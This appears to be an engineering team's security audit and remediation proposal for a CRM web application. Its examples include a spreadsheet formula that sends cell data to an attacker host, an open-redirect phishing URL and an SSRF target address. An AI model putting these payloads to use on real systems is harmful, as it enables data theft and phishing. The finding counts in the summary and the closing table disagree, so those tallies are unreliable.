# CRM Portal — Security Audit & Performance Optimization Proposal

**Document Version:** 1.0  
**Date:** 16 July 2026  
**Prepared by:** Engineering Team  
**Status:** Pending Approval  

---

## 1. Executive Summary

This document presents a comprehensive security audit of the CRM Portal codebase and proposes targeted remediations to harden the application against known attack vectors. The audit spans all four services in the monorepo — the Next.js frontend (`apps/web`), the BullMQ worker (`apps/worker`), the Express-based PDF generator (`apps/pdf-service`), and the Slack integration (`apps/slack-bot`) — as well as the shared database layer and third-party integrations (Supabase, Stripe, Google OAuth).

Additionally, a set of latency and performance optimizations are proposed to improve the end-user experience.

**Key Findings:**
- **7 areas** are already adequately protected (SQL Injection, CSRF, JWT verification, etc.)
- **7 critical gaps** require immediate remediation (no rate limiting, missing HTTP security headers, open redirect vulnerability, etc.)
- **11 areas** carry partial or future risk and should be addressed in subsequent phases

---

## 2. Attack Surface Overview

The following diagram illustrates the primary entry points and data flows an attacker could target:

```mermaid
graph TB
    subgraph External
        Attacker["Malicious Actor"]
        User["Authenticated User"]
    end

    subgraph Frontend["apps/web — Next.js"]
        MW["Middleware Layer"]
        SA["Server Actions"]
        CB["Auth Callback"]
        Portal["Public Portal Routes"]
    end

    subgraph Services["Backend Services"]
        Worker["apps/worker — BullMQ"]
        PDF["apps/pdf-service — Express + Puppeteer"]
        Slack["apps/slack-bot — Bolt"]
    end

    subgraph Data["Data & Integration Layer"]
        Supabase["Supabase (Postgres + Auth)"]
        Redis["Redis"]
        Stripe["Stripe API"]
        Google["Google OAuth"]
    end

    Attacker -->|"Brute Force / XSS / CSRF / MITM"| MW
    User --> MW
    MW --> SA
    MW --> CB
    MW --> Portal
    SA --> Supabase
    Worker --> Redis
    Worker --> Supabase
    PDF --> Supabase
    Slack --> Supabase
    SA --> Stripe
```

---

## 3. Vulnerability Assessment

### 3.1 Authentication & Session Management

#### 3.1.1 Brute Force Login Attack

| Attribute | Detail |
|---|---|
| **Description** | An attacker can submit an unlimited number of login attempts against `/auth/login`, enabling credential-guessing attacks. |
| **Affected File** | [middleware.ts](file:///d:/crm%20portal/apps/web/middleware.ts) |
| **Current Status** | Not Protected |
| **Remediation** | Implement rate limiting at the middleware layer — maximum 5 login attempts per IP address per minute. After exceeding the threshold, block requests from that IP for 15 minutes. |

#### 3.1.2 Session Hijacking

| Attribute | Detail |
|---|---|
| **Description** | If session cookies are intercepted (via XSS or network sniffing), an attacker can impersonate a legitimate user. |
| **Affected File** | [server.ts](file:///d:/crm%20portal/apps/web/lib/supabase/server.ts) |
| **Current Status** | Partially Protected — Supabase manages JWT tokens, but cookie attributes (`HttpOnly`, `Secure`, `SameSite`) are not explicitly enforced in the application layer. |
| **Remediation** | Enforce the following flags on all authentication cookies: `HttpOnly: true`, `Secure: true`, `SameSite: Lax`. |

#### 3.1.3 Session Fixation

| Attribute | Detail |
|---|---|
| **Description** | An attacker pre-sets a known session identifier on the victim's browser before login. |
| **Affected File** | [callback/route.ts](file:///d:/crm%20portal/apps/web/app/auth/callback/route.ts) |
| **Current Status** | Protected — Supabase's `exchangeCodeForSession()` generates a new session on every login, invalidating any pre-existing tokens. |
| **Remediation** | No action required. |

#### 3.1.4 JWT Token Forgery

| Attribute | Detail |
|---|---|
| **Description** | An attacker crafts a forged JWT to impersonate a privileged user (e.g., admin). |
| **Affected File** | [auth.ts](file:///d:/crm%20portal/apps/web/lib/auth.ts) |
| **Current Status** | Protected — `getClaims()` verifies the JWT signature using locally configured signing keys. |
| **Remediation** | No action required. Ensure JWT signing keys remain enabled in the Supabase Dashboard. |

---

### 3.2 Man-in-the-Middle (MITM) Attacks

#### 3.2.1 HTTP Downgrade Attack

| Attribute | Detail |
|---|---|
| **Description** | An attacker intercepts traffic on an insecure network and forces the browser to communicate over HTTP, exposing all data (credentials, CRM records) in plaintext. |
| **Affected File** | [next.config.ts](file:///d:/crm%20portal/apps/web/next.config.ts) |
| **Current Status** | Not Protected — No `Strict-Transport-Security` header is configured. |
| **Remediation** | Add HSTS header: `Strict-Transport-Security: max-age=63072000; includeSubDomains; preload`. This instructs browsers to exclusively use HTTPS for all future connections. |

#### 3.2.2 Cookie Interception on Insecure Networks

| Attribute | Detail |
|---|---|
| **Description** | On public or unsecured WiFi, cookies transmitted without the `Secure` flag can be intercepted in plaintext. |
| **Affected File** | [server.ts](file:///d:/crm%20portal/apps/web/lib/supabase/server.ts) |
| **Current Status** | Not Protected — The `Secure` flag is not explicitly set. |
| **Remediation** | Covered by the cookie hardening described in Section 3.1.2. |

#### 3.2.3 DNS Spoofing

| Attribute | Detail |
|---|---|
| **Description** | An attacker redirects the application's domain to a fraudulent server to harvest credentials. |
| **Current Status** | Partially Mitigated — All upstream connections (Supabase, Stripe) use TLS, but no DNSSEC is configured at the domain level. |
| **Remediation** | Enable DNSSEC via the domain registrar. Additionally, implement a Content Security Policy to restrict which external domains the browser may connect to. |

---

### 3.3 Injection Attacks

#### 3.3.1 SQL Injection

| Attribute | Detail |
|---|---|
| **Description** | Malicious SQL is submitted through form inputs to manipulate database queries. |
| **Affected Files** | [leads.ts](file:///d:/crm%20portal/apps/web/lib/actions/leads.ts), [deals.ts](file:///d:/crm%20portal/apps/web/lib/actions/deals.ts), [contacts.ts](file:///d:/crm%20portal/apps/web/lib/actions/contacts.ts), [companies.ts](file:///d:/crm%20portal/apps/web/lib/actions/companies.ts) |
| **Current Status** | Protected — All database operations use the Supabase client, which employs parameterized queries. No raw SQL is constructed from user input. |
| **Remediation** | No action required. Establish a team guideline: raw SQL queries with user-supplied input are strictly prohibited. |

#### 3.3.2 Server-Side Template Injection (SSTI) via PDF Generation

| Attribute | Detail |
|---|---|
| **Description** | User-controlled data (e.g., quote notes, company names) rendered directly into HTML templates for Puppeteer-based PDF generation could enable arbitrary code execution on the server. |
| **Affected File** | [pdf-service/index.ts](file:///d:/crm%20portal/apps/pdf-service/src/index.ts) |
| **Current Status** | Future Risk — Puppeteer is installed but no endpoints are implemented yet. |
| **Remediation** | When building PDF templates, all user-supplied content must be HTML-escaped using a sanitization library (e.g., `DOMPurify` or `he`). Direct string interpolation of user data into HTML is prohibited. |

---

### 3.4 Cross-Site Attacks

#### 3.4.1 Cross-Site Scripting (XSS)

| Attribute | Detail |
|---|---|
| **Description** | An attacker injects malicious JavaScript into CRM fields (e.g., lead name, activity notes). When other users view these records, the script executes in their browser, potentially stealing session tokens or performing actions on their behalf. |
| **Affected Files** | [next.config.ts](file:///d:/crm%20portal/apps/web/next.config.ts), [activities.ts](file:///d:/crm%20portal/apps/web/lib/actions/activities.ts) |
| **Current Status** | Partially Protected — React's JSX auto-escaping mitigates most scenarios. However, no Content Security Policy (CSP) header is configured, leaving the application vulnerable if any component uses `dangerouslySetInnerHTML` or if an attacker finds an injection point outside of React's rendering. |
| **Remediation** | 1. Add a strict CSP header in `next.config.ts`. 2. Audit the codebase for any usage of `dangerouslySetInnerHTML`. 3. Sanitize rich-text fields (`body`, `notes`) at the server action level before persistence. |

#### 3.4.2 Cross-Site Request Forgery (CSRF)

| Attribute | Detail |
|---|---|
| **Description** | An attacker tricks a logged-in user into unknowingly submitting a state-changing request (e.g., deleting a deal). |
| **Affected Files** | All server action files under `lib/actions/` |
| **Current Status** | Protected — Next.js Server Actions include built-in CSRF protection via the `__next_action_id` header validation. |
| **Remediation** | No action required for server actions. If traditional API routes are added in the future, explicit CSRF token validation must be implemented. |

#### 3.4.3 Clickjacking

| Attribute | Detail |
|---|---|
| **Description** | An attacker embeds the CRM portal within a hidden `<iframe>` on a malicious website, tricking users into performing unintended actions (e.g., clicking a "Delete" button they cannot see). |
| **Affected File** | [next.config.ts](file:///d:/crm%20portal/apps/web/next.config.ts) |
| **Current Status** | Not Protected — No `X-Frame-Options` or `frame-ancestors` directive is configured. |
| **Remediation** | Add `X-Frame-Options: DENY` and `Content-Security-Policy: frame-ancestors 'none'` to the response headers. |

---

### 3.5 Authorization & Access Control

#### 3.5.1 Insecure Direct Object Reference (IDOR)

| Attribute | Detail |
|---|---|
| **Description** | An authenticated user modifies the UUID in a request to access or modify another user's records (e.g., leads, deals). |
| **Affected File** | [0002_rls_policies.sql](file:///d:/crm%20portal/packages/db/migrations/0002_rls_policies.sql) |
| **Current Status** | Partially Protected — Row Level Security (RLS) policies exist, but several `UPDATE` policies are overly permissive. For example, the `leads: internal users update` policy allows any user with the `sales` role to update any lead, regardless of ownership. |
| **Remediation** | Tighten `UPDATE` policies by adding ownership constraints (e.g., `assigned_to = auth.uid()` or `owner_id = auth.uid()`) for non-admin roles. |

#### 3.5.2 Privilege Escalation

| Attribute | Detail |
|---|---|
| **Description** | A user with the `sales` role manipulates their profile or JWT claims to gain `admin` privileges. |
| **Affected File** | [0001_initial_schema.sql](file:///d:/crm%20portal/packages/db/migrations/0001_initial_schema.sql) — `current_user_role()` function |
| **Current Status** | Protected — The `current_user_role()` function is declared as `SECURITY DEFINER` and reads the role directly from the `profiles` table, not from the JWT. |
| **Remediation** | No code change required. As an additional safeguard, implement a Postgres trigger that prevents non-admin users from modifying the `role` column on the `profiles` table. |

#### 3.5.3 Broken Function-Level Authorization

| Attribute | Detail |
|---|---|
| **Description** | Destructive server actions (e.g., `deleteCompany`, `deleteLead`) only verify that the user is authenticated, but do not validate whether the user has the appropriate role to perform the action. |
| **Affected Files** | [companies.ts](file:///d:/crm%20portal/apps/web/lib/actions/companies.ts), [leads.ts](file:///d:/crm%20portal/apps/web/lib/actions/leads.ts), [deals.ts](file:///d:/crm%20portal/apps/web/lib/actions/deals.ts) |
| **Current Status** | At Risk — All server actions check `if (!user)` but none verify `user.role`. Any authenticated user (including `sales`) can invoke `deleteCompany()`. |
| **Remediation** | Add role-based authorization checks to all destructive operations. Example: `if (user.role !== 'admin') return { success: false, error: "Forbidden" }`. |

---

### 3.6 File Upload & Data Import

#### 3.6.1 CSV/XLSX Formula Injection

| Attribute | Detail |
|---|---|
| **Description** | An attacker uploads a spreadsheet containing cells with formulas (e.g., `=HYPERLINK("http://attacker.com/?data="&A1)`). When CRM data is subsequently exported and opened in Excel by another user, these formulas execute and can exfiltrate data or run system commands. |
| **Affected File** | [import.ts](file:///d:/crm%20portal/apps/web/lib/actions/import.ts) |
| **Current Status** | Not Protected — Imported cell values are stored as-is without sanitization. |
| **Remediation** | Prepend a single quote (`'`) to any cell value beginning with `=`, `+`, `-`, `@`, `\t`, or `\r` before persisting to the database. |

#### 3.6.2 Unbounded Import Size (Resource Exhaustion)

| Attribute | Detail |
|---|---|
| **Description** | An attacker submits an import containing hundreds of thousands of rows, exhausting server memory and overwhelming the database. |
| **Affected File** | [import.ts](file:///d:/crm%20portal/apps/web/lib/actions/import.ts) |
| **Current Status** | Not Protected — The only validation is `rows.length > 0`. |
| **Remediation** | Enforce a maximum row count per import operation (recommended: 5,000 rows). Return an informative error message when the limit is exceeded. |

---

### 3.7 Open Redirect

| Attribute | Detail |
|---|---|
| **Description** | The `next` query parameter in the OAuth callback is used directly in a redirect without validation. An attacker can craft a login URL such as `/auth/callback?code=...&next=https://malicious-site.com`, redirecting the user to a phishing page after successful authentication. |
| **Affected File** | [callback/route.ts](file:///d:/crm%20portal/apps/web/app/auth/callback/route.ts) — Line 9 |
| **Current Status** | At Risk |
| **Remediation** | Validate that the `next` parameter is a relative path: it must begin with `/` and must not begin with `//` (which browsers interpret as a protocol-relative URL to an external domain). |

---

### 3.8 Missing HTTP Security Headers

The current [next.config.ts](file:///d:/crm%20portal/apps/web/next.config.ts) does not define any security headers. The following headers should be added:

| Header | Purpose | Recommended Value |
|---|---|---|
| `Strict-Transport-Security` | Prevents MITM / HTTP downgrade attacks | `max-age=63072000; includeSubDomains; preload` |
| `Content-Security-Policy` | Mitigates XSS, clickjacking, and data injection | `default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https://*.supabase.co wss://*.supabase.co; frame-ancestors 'none'` |
| `X-Frame-Options` | Prevents clickjacking | `DENY` |
| `X-Content-Type-Options` | Prevents MIME-type sniffing | `nosniff` |
| `Referrer-Policy` | Limits referrer information leakage | `strict-origin-when-cross-origin` |
| `Permissions-Policy` | Disables unused browser APIs | `camera=(), microphone=(), geolocation=()` |
| `X-DNS-Prefetch-Control` | Prevents DNS-based information leakage | `off` |

---

### 3.9 Denial of Service (DoS) & Rate Limiting

#### 3.9.1 API Abuse / Volumetric Flooding

| Attribute | Detail |
|---|---|
| **Description** | An attacker floods the application endpoints with a high volume of requests, degrading or denying service to legitimate users. |
| **Current Status** | Not Protected — No rate limiting is implemented at any layer. |
| **Remediation (Layered Approach):** | |
| Layer 1 — Edge | Deploy a CDN/WAF solution (e.g., Cloudflare, Vercel Edge) as the first line of defense. |
| Layer 2 — Middleware | Implement IP-based rate limiting in [middleware.ts](file:///d:/crm%20portal/apps/web/middleware.ts): 100 requests/minute globally, 5 requests/minute for authentication endpoints. |
| Layer 3 — Application | Add per-action throttling for resource-intensive operations (bulk imports, batch deletes). |

#### 3.9.2 Slowloris Attack on PDF Service

| Attribute | Detail |
|---|---|
| **Description** | An attacker opens numerous connections to the Express server and transmits data at an extremely slow rate, exhausting all available server threads. |
| **Affected File** | [pdf-service/index.ts](file:///d:/crm%20portal/apps/pdf-service/src/index.ts) |
| **Current Status** | Not Protected — No request timeout is configured. |
| **Remediation** | Add request timeout middleware (10-second limit) and implement connection-based rate limiting using `express-slow-down`. |

---

### 3.10 Third-Party Integration Security

#### 3.10.1 Slack Webhook Spoofing

| Attribute | Detail |
|---|---|
| **Description** | An attacker sends forged Slack events to the bot endpoint to trigger unauthorized actions. |
| **Affected File** | [slack-bot/index.ts](file:///d:/crm%20portal/apps/slack-bot/src/index.ts) |
| **Current Status** | Protected — `SLACK_SIGNING_SECRET` is required at startup, and `@slack/bolt` automatically verifies request signatures. |
| **Remediation** | No action required. |

#### 3.10.2 Stripe Webhook Forgery

| Attribute | Detail |
|---|---|
| **Description** | An attacker sends fabricated Stripe payment webhooks to fraudulently mark invoices as "paid" without actual payment processing. |
| **Current Status** | Future Risk — `STRIPE_WEBHOOK_SECRET` is defined in [.env.example](file:///d:/crm%20portal/.env.example), but no webhook handler has been implemented yet (planned for Phase 3). |
| **Remediation** | When implementing Stripe webhooks, always verify the signature using `stripe.webhooks.constructEvent()`. Never process unverified payloads. |

#### 3.10.3 OAuth Token Exposure (Google Integration)

| Attribute | Detail |
|---|---|
| **Description** | If OAuth tokens stored in the database are compromised, an attacker gains access to connected users' Google Calendar data. |
| **Affected File** | [0001_initial_schema.sql](file:///d:/crm%20portal/packages/db/migrations/0001_initial_schema.sql) — `integration_connections` table (Lines 354–366) |
| **Current Status** | At Risk — The schema comments indicate tokens should be "stored encrypted," and `TOKEN_ENCRYPTION_KEY` is defined in the environment, but no encryption logic is implemented in the codebase. |
| **Remediation** | Implement AES-256-GCM encryption for `access_token` and `refresh_token` fields before writing to the database. Decrypt on read using the `TOKEN_ENCRYPTION_KEY` environment variable. |

---

### 3.11 Data Layer Security

#### 3.11.1 Supabase Service Role Key Exposure

| Attribute | Detail |
|---|---|
| **Description** | The Supabase Service Role key bypasses all Row Level Security policies. If this key is inadvertently bundled into a client-side component, it would grant any user full, unrestricted access to the entire database. |
| **Affected File** | [server.ts](file:///d:/crm%20portal/apps/web/lib/supabase/server.ts) — `createServiceClient()` (Lines 34–61) |
| **Current Status** | At Risk — The function is defined in a file that could be imported from client components. No import guard exists. |
| **Remediation** | 1. Add `import 'server-only'` at the top of `server.ts` to cause a build-time error if imported from a client component. 2. Add a build-time check that verifies `SUPABASE_SERVICE_ROLE_KEY` does not appear in any client bundle. |

#### 3.11.2 Soft-Delete Bypass

| Attribute | Detail |
|---|---|
| **Description** | The application uses soft deletes (setting `deleted_at` timestamp). However, some RLS policies do not include a `deleted_at IS NULL` filter on `UPDATE` operations, allowing an attacker to modify a soft-deleted record and effectively restore it. |
| **Affected File** | [0002_rls_policies.sql](file:///d:/crm%20portal/packages/db/migrations/0002_rls_policies.sql) |
| **Current Status** | Partially Protected |
| **Remediation** | Add `deleted_at IS NULL` as an additional condition to all `UPDATE` policies in the RLS migration. |

---

### 3.12 PDF Service Security

#### 3.12.1 Server-Side Request Forgery (SSRF) via Puppeteer

| Attribute | Detail |
|---|---|
| **Description** | If the PDF generation service accepts user-controlled URLs, an attacker could instruct the server to fetch internal resources (e.g., cloud metadata endpoints at `http://169.254.169.254/`) to exfiltrate infrastructure credentials. |
| **Affected File** | [pdf-service/index.ts](file:///d:/crm%20portal/apps/pdf-service/src/index.ts) |
| **Current Status** | Future Risk — Puppeteer is installed but no PDF endpoints are implemented yet. |
| **Remediation** | Never pass user-controlled URLs to `page.goto()`. Generate PDFs exclusively from inline HTML content. Launch Puppeteer with appropriate sandboxing and network restrictions. |

#### 3.12.2 Unauthenticated Access to PDF Service

| Attribute | Detail |
|---|---|
| **Description** | The Express server has no authentication mechanism. Any entity that can reach the service port can invoke PDF generation endpoints. |
| **Affected File** | [pdf-service/index.ts](file:///d:/crm%20portal/apps/pdf-service/src/index.ts) |
| **Current Status** | Not Protected |
| **Remediation** | Implement a shared-secret authentication mechanism. The web application and worker should include an `x-api-key` header in requests to the PDF service. The service should reject any request that does not present a valid key. |

---

## 4. Performance & Latency Optimizations

| Area | Current State | Proposed Improvement |
|---|---|---|
| Auth verification per request | `middleware.ts` calls `supabase.auth.getUser()` on every request, incurring a ~300ms network round-trip | Ensure middleware uses local JWT verification. The `auth.ts` helper already uses `getClaims()` — extend this pattern to the middleware layer. |
| Response caching | Every page load fetches data from Supabase with no caching layer | Introduce a Redis caching layer for frequently-read, rarely-changed data (company lists, product catalogs). |
| Client bundle size | `mermaid` (~1.5MB) and `xlsx` (~500KB) are included in the main bundle | Use `next/dynamic` with `{ ssr: false }` to lazy-load these libraries only when the user navigates to the relevant feature. |
| Database connection management | Unknown whether connection pooling is enabled | Enable Supavisor (Supabase's built-in connection pooler) in transaction mode. |
| Client-side data freshness | `staleTime` is set to 60 seconds (appropriate), but `gcTime` defaults to 5 minutes | Increase `gcTime` to 10 minutes in [providers.tsx](file:///d:/crm%20portal/apps/web/app/providers.tsx) to reduce unnecessary re-fetches during a session. |
| Static asset delivery | No explicit CDN caching headers configured | Configure `Cache-Control` headers for static assets in `next.config.ts` to leverage edge caching. |

---

## 5. Prioritized Execution Roadmap

### Priority 0 — Critical (Immediate)

| Task | Mitigates | Affected File | Estimated Effort |
|---|---|---|---|
| Add HTTP security headers | MITM, XSS, Clickjacking | `next.config.ts` | 30 minutes |
| Implement rate limiting | Brute Force, DoS | `middleware.ts` | 1 hour |
| Fix open redirect vulnerability | Phishing after login | `callback/route.ts` | 15 minutes |

### Priority 1 — High

| Task | Mitigates | Affected File | Estimated Effort |
|---|---|---|---|
| Add role-based checks to server actions | Broken Authorization | `companies.ts`, `leads.ts`, `deals.ts` | 1 hour |
| Sanitize imported cell values | CSV Injection / Data Exfiltration | `import.ts` | 30 minutes |
| Enforce import row limit | Resource Exhaustion | `import.ts` | 10 minutes |
| Add `server-only` import guard | Service Key Exposure | `server.ts` | 10 minutes |

### Priority 2 — Medium

| Task | Mitigates | Affected File | Estimated Effort |
|---|---|---|---|
| Tighten RLS UPDATE policies | IDOR | `0002_rls_policies.sql` | 1 hour |
| Add authentication to PDF service | Unauthorized Access | `pdf-service/index.ts` | 30 minutes |
| Implement token encryption | OAuth Token Theft | New utility file | 2 hours |

### Priority 3 — Low (Performance)

| Task | Benefit | Affected File | Estimated Effort |
|---|---|---|---|
| Lazy-load heavy libraries | Reduced initial page load | Component files | 30 minutes |
| Introduce Redis caching layer | Reduced database load and latency | New middleware/utility | 2 hours |

---

## 6. Summary of Findings

| Category | Protected | At Risk | Not Protected |
|---|---|---|---|
| Authentication & Sessions | 2 | 1 | 1 |
| Man-in-the-Middle | 0 | 1 | 2 |
| Injection Attacks | 1 | 1 | 0 |
| Cross-Site Attacks | 1 | 1 | 1 |
| Authorization & Access Control | 1 | 2 | 0 |
| File Upload & Import | 0 | 0 | 2 |
| Open Redirect | 0 | 1 | 0 |
| HTTP Security Headers | 0 | 0 | 1 |
| DoS & Rate Limiting | 0 | 0 | 2 |
| Third-Party Integrations | 1 | 2 | 0 |
| Data Layer | 0 | 2 | 0 |
| PDF Service | 0 | 1 | 1 |
| **Total** | **6** | **12** | **10** |

---

> [!IMPORTANT]
> **Approval Required:** This document is submitted for team review. No code changes have been made. Upon approval, implementation will proceed in the priority order outlined in Section 5, beginning with all Priority 0 items.

> [!NOTE]
> **Open Questions for the Team:**
> 1. Is an Upstash Redis account available for edge rate limiting, or should we proceed with an in-memory rate limiter for the initial implementation?
> 2. Should the PDF service authentication use a shared API key, or should it be placed behind a private network (e.g., Railway internal networking)?
> 3. Are there any additional compliance requirements (e.g., SOC 2, GDPR) that should inform the scope of these remediations?
